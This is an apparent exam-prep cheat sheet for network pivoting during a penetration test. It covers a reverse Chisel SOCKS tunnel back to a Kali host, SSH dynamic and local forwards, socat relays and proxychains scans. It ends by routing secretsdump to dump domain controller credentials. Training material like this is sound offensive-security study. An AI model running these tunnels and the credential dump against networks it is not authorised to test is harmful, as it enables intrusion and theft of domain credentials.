# Pivoting & tunneling

Use when a foothold can't reach the subnets where the DC lives. All commands run on
the Kali box unless marked "on the foothold".

## Choose the pivot by what the foothold gives you

| You have on the foothold | Pivot |
|---|---|
| SSH access | `ssh -L` / `ssh -D 1080` SOCKS proxy |
| Windows shell (psexec/wmiexec) | upload Chisel.exe, reverse Chisel tunnel |
| Web app RCE, no shell | try Metasploit autoroute or a simple socat relay |
| Any TCP reachability | chisel / socat port-forward |

## Chisel (most common on the exam)

```bash
# Kali:
chisel server -p 8000 --reverse
# on the foothold (upload chisel from your HTTP server: python3 -m http.server 80):
./chisel.exe client KALI_IP:8000 R:socks
# then in a third Kali terminal:
sudo sed -i 's/^#socks4a/socks4a/' /etc/proxychains.conf   # or use -q -f options
proxychains -q nmap -sT -Pn -p 80,445,3389 TARGET_IP
proxychains -q netexec smb SUBNET/MASK -u USER -p PASS
# why: SOCKS pivot through the foothold; -sT (connect scan) because proxychains
# cannot do raw SYN scans
```

- **Look for:** pivot works when proxychains-nmap sees hosts the foothold can reach.
- **Note:** tools that use raw sockets (regular nmap SYN scan, Responder, mitm6)
  **cannot go through proxychains** — those need a proper interface route
  (`ip route add SUBNET via FOOTHOLD_IP` when the foothold is your gateway) or a
  full tunnel (SSH `-w`/VTun, or Metasploit's autoroute with a SOCKS auxiliary), or
  must be run from the foothold itself (e.g. upload Responder binaries). Advise
  accordingly, don't pretend SOCKS covers it.

## SSH tunneling (Linux footholds)

```bash
ssh -D 1080 user@FOOTHOLD_IP            # SOCKS proxy through the foothold
ssh -L 8443:INTERNAL_HOST:443 user@FOOTHOLD_IP   # single-port forward for a web panel
ssh -L 33890:INTERNAL_HOST:3389 user@FOOTHOLD_IP # then: rdesktop 127.0.0.1:33890
```

## socat quick relays

```bash
# on the foothold (Linux): forward local 4445 to an internal host's 445
socat TCP-LISTEN:4445,reuseaddr,fork TCP:INTERNAL_HOST:445
# on Kali: connect to FOOTHOLD_IP:4445 as if it were INTERNAL_HOST:445
```

- **Why socat:** when you only need one service on one host and chisel is overkill.
- **Decision:** once the DC's IP is reachable through the pivot, hand back to
  [ad-chain.md](ad-chain.md) — NetExec/BloodHound/impacket all work fine through
  proxychains (they're pure TCP), and the final `secretsdump.py -just-dc` through
  the pivot is the exam's money shot.
